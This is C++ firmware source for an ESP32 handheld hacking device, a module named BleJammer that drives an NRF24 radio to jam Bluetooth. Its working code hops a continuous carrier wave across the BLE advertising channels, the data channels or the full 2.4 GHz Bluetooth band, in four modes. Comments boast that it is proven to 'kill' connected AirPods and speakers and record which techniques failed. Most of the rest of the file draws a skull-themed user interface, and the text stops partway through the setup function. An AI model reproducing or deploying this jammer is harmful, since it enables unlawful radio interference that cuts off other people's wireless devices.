// ===========================================================================
// HailCat BleJammer - split out of bluetooth_attacks.cpp (Stage 3, Part C).
// Body is verbatim, including the namespace wrapper.
#include "bluetooth_attacks.h"
#include "ble/ble_common.h"
#include "shared.h"
#include "touch_buttons.h"
#include "utils.h"
#include "icon.h"
#include "nrf24_config.h"
#include "spi_manager.h"
#include "wp_loot_viewer.h"
#include <BLEDevice.h>
#include <BLEAdvertising.h>
#include <SPI.h>
#include <WiFi.h>
#include <SD.h>
#include "esp_gap_ble_api.h"
#include "esp_bt_main.h"
#include "esp_bt.h"
#include "esp_wifi.h"

// ===========================================================================

// ═══════════════════════════════════════════════════════════════════════════
// BLE JAMMER IMPLEMENTATION - NRF24L01+PA+LNA Continuous Carrier Wave
// Targets Bluetooth 2.402-2.480 GHz band (79 channels)
// Uses same proven NRF24 technique as WLAN Jammer
// Modes: ALL CHANNELS | ADV ONLY (Ch37/38/39) | DATA ONLY
// ═══════════════════════════════════════════════════════════════════════════

namespace BleJammer {

// ═══════════════════════════════════════════════════════════════════════════
// BLE CHANNEL MAPPING
// ═══════════════════════════════════════════════════════════════════════════
// Bluetooth uses 79 x 1MHz channels: 2.402 - 2.480 GHz
// NRF24 channel N = 2400 + N MHz
// BT channel 0 (2402 MHz) = NRF24 channel 2
// BT channel 78 (2480 MHz) = NRF24 channel 80
//
// BLE Advertising channels (most effective targets):
//   Ch 37 = 2402 MHz = NRF24 ch 2
//   Ch 38 = 2426 MHz = NRF24 ch 26
//   Ch 39 = 2480 MHz = NRF24 ch 80
// ═══════════════════════════════════════════════════════════════════════════

#define BJ_BT_NRF_START    2     // BT channel 0 = NRF channel 2
#define BJ_BT_NRF_END      80    // BT channel 78 = NRF channel 80

// BLE Advertising channel NRF24 mappings (used by equalizer display markers)
static const uint8_t BJ_ADV_CHANNELS[] = {2, 26, 80};  // Ch37, Ch38, Ch39
#define BJ_ADV_COUNT 3

// ═══════════════════════════════════════════════════════════════════════════
// CHANNEL ARRAYS — Bruce firmware pattern (PROVEN WORKING ON AIRPODS)
// Bruce: startConstCarrier() once → setChannel() in tight loop = KILLS BLE
// We tried raw SPI, data flooding, CE toggling — all FAILED.
// Bruce's simple pattern WORKS. Don't overthink it.
// ═══════════════════════════════════════════════════════════════════════════

// BLE channels — NRF24 ch 2-41 (all 40 BLE data + advertising channels)
// This is what kills CONNECTED devices (AirPods, speakers, headphones)
static const uint8_t BJ_BLE_CHANNELS[] = {
     2,  3,  4,  5,  6,  7,  8,  9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21,
    22, 23, 24, 25, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 41
};
#define BJ_BLE_COUNT 40

// BLE Advertising Priority — Bruce firmware's exact channel set
// Targets ADV frequencies (2402/2426/2480 MHz) + adjacent channels for splash
static const uint8_t BJ_BLE_ADV_CHANNELS[] = {37, 38, 39, 1, 2, 3, 25, 26, 27, 79, 80, 81};
#define BJ_BLE_ADV_COUNT 12

// Full Bluetooth band — NRF24 ch 2-80 (all 79 BT channels)
static const uint8_t BJ_BT_CHANNELS[] = {
     2,  3,  4,  5,  6,  7,  8,  9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21,
    22, 23, 24, 25, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 41,
    42, 43, 44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61,
    62, 63, 64, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 76, 77, 78, 79, 80
};
#define BJ_BT_COUNT 79

// ADV KILL — ONLY the 3 BLE advertising channels (maximum focus)
// BLE adv ch 37 = 2402 MHz = NRF24 ch 2
// BLE adv ch 38 = 2426 MHz = NRF24 ch 26
// BLE adv ch 39 = 2480 MHz = NRF24 ch 80
// Each channel gets 33% of jammer time — nowhere to reconnect
static const uint8_t BJ_ADV_KILL_CHANNELS[] = {2, 26, 80};
#define BJ_ADV_KILL_COUNT 3

// Jamming modes
#define BJ_MODE_BLE      0    // BLE data+adv channels — kills connected devices
#define BJ_MODE_BLE_ADV  1    // BLE advertising priority — disrupts discovery/pairing
#define BJ_MODE_BT       2    // Full Bluetooth band — maximum coverage
#define BJ_MODE_ADV_KILL 3    // ADV KILL — 3 channels only, maximum range
#define BJ_MODE_COUNT    4
static const char* BJ_MODE_NAMES[] = {"BLE", "BLE ADV", "BLUETOOTH", "ADV KILL"};

// Mode channel pointers for clean loop access
// Adaptive dwell: target ~1.5ms sweep regardless of channel count
// Fewer channels = longer dwell per channel = same sweep rate for all modes
struct BjJamMode {
    const uint8_t* channels;
    int count;
    int dwellUs;  // microseconds to sit on each channel
};
static const BjJamMode bjModes[] = {
    {BJ_BLE_CHANNELS,      BJ_BLE_COUNT,      38},   // 40ch × 38us = 1.52ms sweep
    {BJ_BLE_ADV_CHANNELS,  BJ_BLE_ADV_COUNT,  125},  // 12ch × 125us = 1.50ms sweep
    {BJ_BT_CHANNELS,       BJ_BT_COUNT,       19},   // 79ch × 19us = 1.50ms sweep
    {BJ_ADV_KILL_CHANNELS, BJ_ADV_KILL_COUNT, 500}   //  3ch × 500us = 1.50ms sweep — MAXIMUM FOCUS
};

// ═══════════════════════════════════════════════════════════════════════════
// DISPLAY CONSTANTS - 85-BAR EQUALIZER (matches WLAN/SubGHz Jammer)
// ═══════════════════════════════════════════════════════════════════════════
#define BJ_GRAPH_X      2
#define BJ_GRAPH_Y      155
#define BJ_GRAPH_WIDTH  GRAPH_FULL_W
#define BJ_GRAPH_HEIGHT 106
#define BJ_NUM_BARS     85

// Skull rows - 3 rows of 8 = 24 skulls (matches SubGHz Jammer)
#define BJ_SKULL_Y           (SCREEN_HEIGHT - 55)
#define BJ_SKULL_ROWS        3
#define BJ_SKULL_ROW_SPACING 18
#define BJ_SKULL_NUM         8

// ═══════════════════════════════════════════════════════════════════════════
// STATE VARIABLES
// ═══════════════════════════════════════════════════════════════════════════
static bool initialized = false;
static bool exitRequested = false;
static volatile bool jamming = false;           // volatile — shared between cores
static int currentMode = BJ_MODE_BLE_ADV;        // Default BLE ADV — proven AirPod killer
static volatile int currentNRFChannel = BJ_BT_NRF_START;  // volatile — read by display, written by jam task
static volatile int hopIndex = 0;
static unsigned long lastDisplayTime = 0;
static volatile int bjHitCount = 0;             // volatile — incremented by jam task, read by display

// Equalizer heat levels
static uint8_t channelHeat[BJ_NUM_BARS] = {0};
static int skullFrame = 0;

// ═══════════════════════════════════════════════════════════════════════════
// DUAL-CORE JAMMER — FreeRTOS task on Core 0
// NRF24 uses VSPI (GPIO 18/19/23). Display uses HSPI (GPIO 12/13/14).
// Separate hardware SPI buses = zero conflict. Jammer runs 100% duty cycle
// on core 0 while display animations run full speed on core 1.
// ═══════════════════════════════════════════════════════════════════════════
static TaskHandle_t bjJamTaskHandle = NULL;
static volatile bool bjJamTaskRunning = false;
static volatile bool bjJamTaskDone = false;      // task signals when cleanup is complete
static volatile int bjJamMode = BJ_MODE_BLE_ADV; // shadow of currentMode for jam task

static void bjJamTask(void* param) {
    // ═══════════════════════════════════════════════════════════════════════
    // ALL SPI + NRF24 operations happen HERE on core 0.
    // ESP32 SPI driver registers ISR on the core that calls spi_bus_initialize().
    // If we init on core 1 and use from core 0, transactions are malformed/weak.
    // Solution: init, use, AND cleanup all on core 0. Core 1 never touches radio.
    // ═══════════════════════════════════════════════════════════════════════

    // Init SPI on THIS core
    SPI.end();
    delay(2);
    SPI.begin(RADIO_SPI_SCK, RADIO_SPI_MISO, RADIO_SPI_MOSI, NRF24_CSN);
    delay(5);

    // Init radio on THIS core
    if (!nrf24Radio.begin()) {
        Serial.println("[BLEJAM] Core 0: NRF24 begin() FAILED");
        bjJamTaskDone = true;
        vTaskDelete(NULL);
        return;
    }

    // startConstCarrier — continuous wave, 100% duty cycle, ALWAYS transmitting
    // setChannel() just steers the frequency — carrier never stops
    // This is what was PROVEN to kill AirPods on the spectrum analyzer
    nrf24Radio.stopListening();
    nrf24Radio.setPALevel(RF24_PA_MAX);
    nrf24Radio.startConstCarrier(RF24_PA_MAX, 50);
    nrf24Radio.setAddressWidth(5);
    nrf24Radio.setPayloadSize(2);
    nrf24Radio.setDataRate(RF24_2MBPS);

    Serial.printf("[BLEJAM] Core 0: SPI + NRF24 initialized, CW carrier active, isPVariant=%d\n",
                  nrf24Radio.isPVariant());

    int localHop = 0;
    int yieldCounter = 0;

    while (bjJamTaskRunning) {
        int mode = bjJamMode;  // local copy to avoid race
        const BjJamMode& m = bjModes[mode];

        localHop++;
        if (localHop >= m.count) localHop = 0;

        uint8_t ch = m.channels[localHop];
        nrf24Radio.setChannel(ch);  // Carrier stays ON, just hops frequency
        delayMicroseconds(m.dwellUs);  // Adaptive dwell — all modes sweep at ~1.5ms

        // Update shared state for display (volatile, races OK for display)
        currentNRFChannel = ch;
        hopIndex = localHop;
        bjHitCount++;

        // Feed watchdog on core 0 — yield every 100 hops
        // Without this, the idle task starves and watchdog reboots the ESP32
        yieldCounter++;
        if (yieldCounter >= 100) {
            yieldCounter = 0;
            vTaskDelay(1);  // 1 tick (~1ms) — keeps WDT happy, 99% duty cycle
        }
    }

    // Cleanup on THIS core — core 1 must NOT touch radio while task is alive
    // Full chip reinit required: startConstCarrier() calls disableCRC() which
    // trashes CONFIG register. stopConstCarrier() never re-enables CRC.
    // begin() reinitializes ALL registers to known defaults.
    nrf24Radio.stopConstCarrier();
    nrf24Radio.begin();
    nrf24Radio.powerDown();
    SPI.end();

    Serial.println("[BLEJAM] Core 0: Radio fully reset + powered down, SPI released");
    bjJamTaskDone = true;
    vTaskDelete(NULL);
}

// Short display names for FreeMonoBold18pt (must fit 240px screen)
static const char* BJ_MODE_DISPLAY[] = {"BLE", "BLE ADV", "BT FULL", "ADV KILL"};

// ═══════════════════════════════════════════════════════════════════════════
// SKULL ICONS (same set as WLAN/SubGHz Jammer)
// ═══════════════════════════════════════════════════════════════════════════
static const unsigned char* bjSkulls[] = {
    bitmap_icon_skull_wifi,
    bitmap_icon_skull_bluetooth,
    bitmap_icon_skull_jammer,
    bitmap_icon_skull_subghz,
    bitmap_icon_skull_ir,
    bitmap_icon_skull_tools,
    bitmap_icon_skull_setting,
    bitmap_icon_skull_about
};

// ═══════════════════════════════════════════════════════════════════════════
// ICON BAR - 6 icons (matches SubGHz Jammer layout)
// Back(10) | Toggle(60) | PrevMode(105) | NextMode(140) | Antenna(180) | Cycle(215)
// ═══════════════════════════════════════════════════════════════════════════
#define BJ_ICON_SIZE 16
#define BJ_ICON_NUM  6
static int bjIconX[BJ_ICON_NUM] = {10, 60, 105, 140, 180, 215};
static const unsigned char* bjIcons[BJ_ICON_NUM] = {
    bitmap_icon_go_back,           // 0: Back
    bitmap_icon_start,             // 1: Toggle ON/OFF
    bitmap_icon_sort_down_minus,   // 2: Prev mode
    bitmap_icon_sort_up_plus,      // 3: Next mode
    bitmap_icon_antenna,           // 4: NRF24 status indicator
    bitmap_icon_recycle            // 5: Cycle mode
};

// ═══════════════════════════════════════════════════════════════════════════
// JAMMER ENGINE — Bruce firmware pattern (PROVEN ON AIRPODS)
// startConstCarrier() ONCE → setChannel() in tight loop
// DO NOT use raw SPI. DO NOT use data flooding. DO NOT clear REUSE_TX_PL.
// The REUSE_TX_PL flag set by startConstCarrier() on P-variant chips is
// what makes the chip continuously retransmit — it's the FEATURE, not a bug.
// We wasted an entire day trying to "fix" this. Bruce proves it works.
// ═══════════════════════════════════════════════════════════════════════════

// Helper: check if NRF channel is a BLE advertising channel (for equalizer display)
static bool bjIsAdvChannel(int ch) {
    return (ch == 2 || ch == 26 || ch == 80);
}

// ═══════════════════════════════════════════════════════════════════════════
// UI DRAWING FUNCTIONS
// ═══════════════════════════════════════════════════════════════════════════

static void drawIconBar() {
    tft.drawLine(0, ICON_BAR_TOP, SCREEN_WIDTH, ICON_BAR_TOP, HALEHOUND_MAGENTA);
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_GUNMETAL);
    for (int i = 0; i < BJ_ICON_NUM; i++) {
        uint16_t color = HALEHOUND_MAGENTA;
        if (i == 1 && jamming) color = HALEHOUND_HOTPINK;   // Toggle icon hot when jamming
        if (i == 4 && jamming) color = HALEHOUND_HOTPINK;  // Antenna icon hot when jamming
        tft.drawBitmap(bjIconX[i], ICON_BAR_Y, bjIcons[i], BJ_ICON_SIZE, BJ_ICON_SIZE, color);
    }
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);
}

// Helper to draw centered FreeFont text (Proto Kill style)
static void bjDrawFreeFont(int y, const char* text, uint16_t color, const GFXfont* font) {
    tft.setFreeFont(font);
    tft.setTextColor(color, TFT_BLACK);
    int w = tft.textWidth(text);
    int x = (SCREEN_WIDTH - w) / 2;
    if (x < 0) x = 0;
    tft.setCursor(x, y);
    tft.print(text);
    tft.setFreeFont(NULL);
}

// Chromatic aberration / glitch text - corrupted hacker aesthetic
static void bjDrawGlitchText(int y, const char* text, const GFXfont* font) {
    tft.setFreeFont(font);
    int w = tft.textWidth(text);
    int x = (SCREEN_WIDTH - w) / 2;
    if (x < 0) x = 0;

    // Pass 1: Cyan ghost offset left-up
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(x - 1, y - 1);
    tft.print(text);

    // Pass 2: Hot pink ghost offset right-down
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setCursor(x + 1, y + 1);
    tft.print(text);

    // Pass 3: White main text on top
    tft.setTextColor(TFT_WHITE);
    tft.setCursor(x, y);
    tft.print(text);

    tft.setFreeFont(NULL);
}

static void drawBjMainUI() {
    // Clear main area
    tft.fillRect(0, 38, SCREEN_WIDTH, 115, TFT_BLACK);

    // Title line (Proto Kill style)
    tft.drawLine(0, 38, SCREEN_WIDTH, 38, HALEHOUND_HOTPINK);
    tft.setFreeFont(NULL);
    tft.setTextSize(1);
    tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
    tft.setCursor(70, 45);
    tft.print("BLE JAMMER");
    tft.drawLine(0, 56, SCREEN_WIDTH, 56, HALEHOUND_HOTPINK);

    // Rounded frame for main content (Proto Kill style)
    tft.drawRoundRect(10, 60, CONTENT_INNER_W, 70, 8, HALEHOUND_VIOLET);
    tft.drawRoundRect(11, 61, CONTENT_INNER_W - 2, 68, 7, HALEHOUND_GUNMETAL);

    // Mode Name - Nosifer18pt with glitch effect
    tft.fillRect(15, 65, SCREEN_WIDTH - 30, 30, TFT_BLACK);
    bjDrawGlitchText(90, BJ_MODE_DISPLAY[currentMode], &Nosifer_Regular12pt7b);

    // Status - Nosifer12pt
    tft.fillRect(15, 100, SCREEN_WIDTH - 30, 25, TFT_BLACK);
    if (jamming) {
        bjDrawFreeFont(120, "JAMMING", HALEHOUND_HOTPINK, &Nosifer_Regular10pt7b);
    } else {
        bjDrawFreeFont(120, "STANDBY", HALEHOUND_GUNMETAL, &Nosifer_Regular10pt7b);
    }

    // Stats line - default font
    tft.setFreeFont(NULL);
    tft.fillRect(0, SCALE_Y(135), SCREEN_WIDTH, 15, TFT_BLACK);
    tft.setTextSize(1);
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(10, SCALE_Y(140));
    tft.printf("CH:%03d", currentNRFChannel);
    tft.setTextColor(jamming ? HALEHOUND_HOTPINK : HALEHOUND_VIOLET, TFT_BLACK);
    tft.setCursor(SCALE_X(80), SCALE_Y(140));
    tft.printf("CH#:%d", bjModes[currentMode].count);
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(SCALE_X(170), SCALE_Y(140));
    tft.printf("HITS:%d", bjHitCount);

    // Separator before equalizer
    tft.drawLine(0, 152, SCREEN_WIDTH, 152, HALEHOUND_HOTPINK);
}

static void bjUpdateStatus() {
    // Fast partial update - content inside the frame only
    tft.fillRect(15, 65, SCREEN_WIDTH - 30, 60, TFT_BLACK);
    bjDrawGlitchText(90, BJ_MODE_DISPLAY[currentMode], &Nosifer_Regular12pt7b);
    if (jamming) {
        bjDrawFreeFont(120, "JAMMING", HALEHOUND_HOTPINK, &Nosifer_Regular10pt7b);
    } else {
        bjDrawFreeFont(120, "STANDBY", HALEHOUND_GUNMETAL, &Nosifer_Regular10pt7b);
    }
}

static void bjUpdateStats() {
    // Fast partial update - stats line only
    tft.setFreeFont(NULL);
    tft.setTextSize(1);
    tft.fillRect(10, SCALE_Y(140), 60, 10, TFT_BLACK);
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(10, SCALE_Y(140));
    tft.printf("CH:%03d", currentNRFChannel);
    tft.fillRect(SCALE_X(80), SCALE_Y(140), 80, 10, TFT_BLACK);
    tft.setTextColor(jamming ? HALEHOUND_HOTPINK : HALEHOUND_VIOLET, TFT_BLACK);
    tft.setCursor(SCALE_X(80), SCALE_Y(140));
    tft.printf("CH#:%d", bjModes[currentMode].count);
    tft.fillRect(SCALE_X(170), SCALE_Y(140), 70, 10, TFT_BLACK);
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(SCALE_X(170), SCALE_Y(140));
    tft.printf("HITS:%d", bjHitCount);
}

// Forward declaration
static void drawAdvMarkers();

// ═══════════════════════════════════════════════════════════════════════════
// EQUALIZER HEAT LOGIC (matches WLAN/SubGHz Jammer pattern)
// ═══════════════════════════════════════════════════════════════════════════

static void updateChannelHeat() {
    if (!jamming) {
        // Decay all channels when not jamming
        for (int i = 0; i < BJ_NUM_BARS; i++) {
            if (channelHeat[i] > 0) {
                channelHeat[i] = channelHeat[i] / 2;  // Fast decay when stopped
            }
        }
        return;
    }

    if (currentMode == BJ_MODE_BLE || currentMode == BJ_MODE_BT) {
        // BLE/BT modes - band hopping, insane equalizer
        for (int i = 0; i < BJ_NUM_BARS; i++) {
            int dist = abs(i - currentNRFChannel);

            if (i == currentNRFChannel) {
                // Direct hit - MAX HEAT
                channelHeat[i] = 125;
            } else if (dist <= 6) {
                // Splash zone - strong heat with falloff
                int splash = 110 - (dist * 12);
                channelHeat[i] = (channelHeat[i] + splash) / 2;
            } else {
                // Background chaos - all bars dance randomly
                int chaos = 50 + random(40);
                channelHeat[i] = (channelHeat[i] + chaos) / 2;
            }
        }
    } else {
        // BLE ADV mode - focused attack on advertising channels
        for (int i = 0; i < BJ_NUM_BARS; i++) {
            bool isCurrentChannel = (i == currentNRFChannel);

            // Distance to nearest ADV channel
            int distToNearest = BJ_NUM_BARS;
            for (int a = 0; a < BJ_ADV_COUNT; a++) {
                int d = abs(i - (int)BJ_ADV_CHANNELS[a]);
                if (d < distToNearest) distToNearest = d;
            }

            if (isCurrentChannel) {
                // Currently being hit - MAX HEAT
                channelHeat[i] = 125;
            } else if (bjIsAdvChannel(i)) {
                // Other ADV channels stay warm
                int baseHeat = 70 + random(30);
                channelHeat[i] = (channelHeat[i] + baseHeat) / 2;
            } else if (distToNearest <= 4) {
                // Splash zone around ADV channels
                int splash = 60 - (distToNearest * 12);
                if (splash < 10) splash = 10;
                channelHeat[i] = (channelHeat[i] + splash) / 2;
            } else {
                // Background - subtle decay
                if (channelHeat[i] > 0) {
                    channelHeat[i] = (channelHeat[i] * 3) / 4;
                }
            }
        }
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// EQUALIZER DISPLAY (85 skinny bars - matches WLAN/SubGHz Jammer)
// ═══════════════════════════════════════════════════════════════════════════

static void drawJammerDisplay() {
    // Update heat levels first
    updateChannelHeat();

    // Clear display area
    tft.fillRect(BJ_GRAPH_X, BJ_GRAPH_Y, BJ_GRAPH_WIDTH, BJ_GRAPH_HEIGHT, TFT_BLACK);

    // Draw frame
    tft.drawRect(BJ_GRAPH_X - 1, BJ_GRAPH_Y - 1, BJ_GRAPH_WIDTH + 2, BJ_GRAPH_HEIGHT + 2, HALEHOUND_MAGENTA);

    int maxBarH = BJ_GRAPH_HEIGHT - 25;

    if (!jamming) {
        // Check if any heat remains (for decay animation)
        bool hasHeat = false;
        for (int i = 0; i < BJ_NUM_BARS; i++) {
            if (channelHeat[i] > 3) { hasHeat = true; break; }
        }

        if (!hasHeat) {
            // Fully stopped - show standby bars
            for (int i = 0; i < BJ_NUM_BARS; i++) {
                int x = BJ_GRAPH_X + (i * BJ_GRAPH_WIDTH / BJ_NUM_BARS);
                int barH = 8 + (i % 5) * 2;  // Slight variation
                int barY = BJ_GRAPH_Y + BJ_GRAPH_HEIGHT - barH - 10;
                tft.drawFastVLine(x, barY, barH, HALEHOUND_GUNMETAL);
                tft.drawFastVLine(x + 1, barY, barH, HALEHOUND_GUNMETAL);
            }

            // Standby text
            tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
            tft.setTextSize(1);
            tft.setCursor(BJ_GRAPH_X + 85, BJ_GRAPH_Y + 5);
            tft.print("STANDBY");

            // ADV channel markers
            drawAdvMarkers();
            return;
        }
    }

    // ═══════════════════════════════════════════════════════════════════════
    // DRAW THE EQUALIZER - 85 skinny bars of FIRE!
    // ═══════════════════════════════════════════════════════════════════════
    for (int i = 0; i < BJ_NUM_BARS; i++) {
        int x = BJ_GRAPH_X + (i * BJ_GRAPH_WIDTH / BJ_NUM_BARS);
        uint8_t heat = channelHeat[i];

        // Bar height based on heat - MORE AGGRESSIVE scaling
        int barH = (heat * maxBarH) / 100;  // Taller bars!
        if (barH > maxBarH) barH = maxBarH;
        if (barH < 8) barH = 8;  // Higher minimum

        int barY = BJ_GRAPH_Y + BJ_GRAPH_HEIGHT - barH - 8;

        // Color based on heat - vibrant gradient from cyan to hot pink
        for (int y = 0; y < barH; y++) {
            float heightRatio = (float)y / (float)barH;
            float heatRatio = (float)heat / 125.0f;

            // More aggressive color gradient
            float ratio = heightRatio * (0.3f + heatRatio * 0.7f);
            if (ratio > 1.0f) ratio = 1.0f;

            // Cyan (0, 207, 255) -> Hot Pink (255, 28, 82)
            uint8_t r = (uint8_t)(ratio * 255);
            uint8_t g = 207 - (uint8_t)(ratio * (207 - 28));
            uint8_t b = 255 - (uint8_t)(ratio * (255 - 82));
            uint16_t color = tft.color565(r, g, b);

            tft.drawFastHLine(x, barY + barH - 1 - y, 2, color);
        }

        // Add glow effect at base for hot bars
        if (heat > 80) {
            tft.drawFastHLine(x, barY + barH, 2, HALEHOUND_HOTPINK);
            tft.drawFastHLine(x, barY + barH + 1, 2, tft.color565(128, 14, 41));
        }
    }

    // ADV channel markers
    drawAdvMarkers();

    // Current frequency display
    if (jamming) {
        tft.fillRect(BJ_GRAPH_X + 50, BJ_GRAPH_Y + 2, 140, 12, TFT_BLACK);
        tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
        tft.setTextSize(1);
        tft.setCursor(BJ_GRAPH_X + 55, BJ_GRAPH_Y + 3);
        tft.printf(">>> %d MHz <<<", 2400 + currentNRFChannel);
    }
}

// Draw BLE advertising channel markers below the equalizer bars
static void drawAdvMarkers() {
    int markerY = BJ_GRAPH_Y + BJ_GRAPH_HEIGHT - 8;

    // ADV37 = NRF ch 2 (bar 2)
    int x37 = BJ_GRAPH_X + (2 * BJ_GRAPH_WIDTH / BJ_NUM_BARS);
    // ADV38 = NRF ch 26 (bar 26)
    int x38 = BJ_GRAPH_X + (26 * BJ_GRAPH_WIDTH / BJ_NUM_BARS);
    // ADV39 = NRF ch 80 (bar 80)
    int x39 = BJ_GRAPH_X + (80 * BJ_GRAPH_WIDTH / BJ_NUM_BARS);

    tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
    tft.setTextSize(1);
    tft.setCursor(x37, markerY);
    tft.print("37");
    tft.setCursor(x38, markerY);
    tft.print("38");
    tft.setTextColor(HALEHOUND_VIOLET, TFT_BLACK);
    tft.setCursor(x39 - 4, markerY);
    tft.print("39");
}

// ═══════════════════════════════════════════════════════════════════════════
// SKULL ROWS - 3x8 with frequency-tracking red indicator
// Active frequency skull turns RED, adjacent skulls glow orange
// ═══════════════════════════════════════════════════════════════════════════

static void drawSkulls() {
    int skullStartX = 10;
    int skullSpacing = (SCREEN_WIDTH - 20) / BJ_SKULL_NUM;

    // Map current NRF channel (2-80) to skull position (0-7)
    int activeSkull = ((currentNRFChannel - BJ_BT_NRF_START) * BJ_SKULL_NUM) / (BJ_BT_NRF_END - BJ_BT_NRF_START + 1);
    if (activeSkull >= BJ_SKULL_NUM) activeSkull = BJ_SKULL_NUM - 1;
    if (activeSkull < 0) activeSkull = 0;

    for (int row = 0; row < BJ_SKULL_ROWS; row++) {
        int rowY = BJ_SKULL_Y + (row * BJ_SKULL_ROW_SPACING);

        for (int i = 0; i < BJ_SKULL_NUM; i++) {
            int x = skullStartX + (i * skullSpacing);
            tft.fillRect(x, rowY, 16, 16, TFT_BLACK);

            uint16_t color;
            if (jamming) {
                int dist = abs(i - activeSkull);

                if (dist == 0) {
                    // ACTIVE FREQUENCY SKULL - PULSING BRIGHT RED
                    int pulse = (skullFrame + (row * 2)) % 4;
                    uint8_t brightness = 180 + (pulse * 25);
                    color = tft.color565(brightness, 0, 0);
                } else if (dist == 1) {
                    // ADJACENT SKULLS - ORANGE/RED GLOW
                    int pulse = (skullFrame + i + (row * 3)) % 6;
                    uint8_t r = 200 + (pulse * 9);
                    uint8_t g = 40 + (pulse * 8);
                    color = tft.color565(r, g, 0);
                } else {
                    // Normal cyan-to-hot-pink wave for distant skulls
                    int phase = (skullFrame + i + (row * 3)) % 8;
                    if (phase < 4) {
                        float ratio = phase / 3.0f;
                        uint8_t r = (uint8_t)(ratio * 255);
                        uint8_t g = 207 - (uint8_t)(ratio * (207 - 28));
                        uint8_t b = 255 - (uint8_t)(ratio * (255 - 82));
                        color = tft.color565(r, g, b);
                    } else {
                        float ratio = (phase - 4) / 3.0f;
                        uint8_t r = 255 - (uint8_t)(ratio * 255);
                        uint8_t g = 28 + (uint8_t)(ratio * (207 - 28));
                        uint8_t b = 82 + (uint8_t)(ratio * (255 - 82));
                        color = tft.color565(r, g, b);
                    }
                }
            } else {
                color = HALEHOUND_GUNMETAL;  // Gray when inactive
            }

            tft.drawBitmap(x, rowY, bjSkulls[i], 16, 16, color);
        }

        // Status text next to skulls on first row only
        if (row == 0) {
            tft.fillRect(skullStartX + (BJ_SKULL_NUM * skullSpacing), rowY, 50, 16, TFT_BLACK);
            tft.setTextColor(jamming ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL, TFT_BLACK);
            tft.setTextSize(1);
            tft.setCursor(skullStartX + (BJ_SKULL_NUM * skullSpacing) + 5, rowY + 4);
            tft.print(jamming ? "TX!" : "OFF");
        }
    }

    skullFrame++;
}

// ═══════════════════════════════════════════════════════════════════════════
// JAMMING CONTROL
// ═══════════════════════════════════════════════════════════════════════════

static void startJamming() {
    // ═══════════════════════════════════════════════════════════════════════
    // DUAL-CORE CONTINUOUS WAVE JAMMER
    // Core 0: FreeRTOS task owns ALL SPI + NRF24. startConstCarrier() for
    //         100% duty cycle continuous wave, setChannel() for tight hopping.
    // Core 1: Display animations at full speed (separate HSPI bus).
    // Core 1 NEVER touches NRF24 while jam task is running.
    // ═══════════════════════════════════════════════════════════════════════

    // Set shared state BEFORE launching task
    hopIndex = 0;
    currentNRFChannel = bjModes[currentMode].channels[0];
    bjHitCount = 0;
    bjJamMode = currentMode;
    bjJamTaskDone = false;
    jamming = true;

    // Launch jam task on core 0 — task handles ALL SPI/radio init on that core
    bjJamTaskRunning = true;
    xTaskCreatePinnedToCore(bjJamTask, "BleJam", 8192, NULL, 1, &bjJamTaskHandle, 0);

    Serial.printf("[BLEJAM] DUAL-CORE Started - Mode: %s, Channels: %d, Core0 task launched\n",
                  BJ_MODE_NAMES[currentMode], bjModes[currentMode].count);
}

static void stopJamming() {
    // Signal jam task to stop — task does its own radio cleanup on core 0
    bjJamTaskRunning = false;

    // Wait for task to finish cleanup (it powers down radio + releases SPI)
    if (bjJamTaskHandle) {
        unsigned long waitStart = millis();
        while (!bjJamTaskDone && (millis() - waitStart < 500)) {
            vTaskDelay(10 / portTICK_PERIOD_MS);
        }
        bjJamTaskHandle = NULL;
    }

    // Re-init SPI on core 1 for other modules (scanner, mousejacker, etc.)
    delay(2);
    SPI.begin(RADIO_SPI_SCK, RADIO_SPI_MISO, RADIO_SPI_MOSI, NRF24_CSN);
    nrf24Radio.begin();
    nrf24Radio.setPALevel(RF24_PA_MAX);
    nrf24Radio.setDataRate(RF24_2MBPS);
    nrf24Radio.setAutoAck(false);
    nrf24Radio.disableCRC();

    jamming = false;
    Serial.println("[BLEJAM] Stopped — core 0 task terminated, SPI restored to core 1");
}

static void nextMode() {
    currentMode = (currentMode + 1) % BJ_MODE_COUNT;
    hopIndex = 0;
    bjJamMode = currentMode;  // sync to jam task (volatile, task picks up next iteration)
}

static void prevMode() {
    currentMode = (currentMode - 1 + BJ_MODE_COUNT) % BJ_MODE_COUNT;
    hopIndex = 0;
    bjJamMode = currentMode;  // sync to jam task
}

// ═══════════════════════════════════════════════════════════════════════════
// SETUP
// ═══════════════════════════════════════════════════════════════════════════

void setup() {
    exitRequested = false;
    jamming = false;
    currentMode = BJ_MODE_BLE;    // Default BLE — kills connected AirPods/speakers
    currentNRFChannel = BJ_BT_NRF_START;
    hopIndex = 0;
    skullFrame = 0;
    bjHitCount = 0;
    memset(channelHeat, 0, sizeof(channelHeat));

    tft.fillScreen(HALEHOUND_BLACK);
    drawStatusBar();
    drawIconBar();

    #if CYD_DEBUG
    Serial.println("[BLEJAM] Initializing BLE Jammer...");
    #endif

    nrf24ClaimSPI();
    if (!nrf24Radio.begin()) {
        tft.setTextColor(HALEHOUND_HOTPINK);
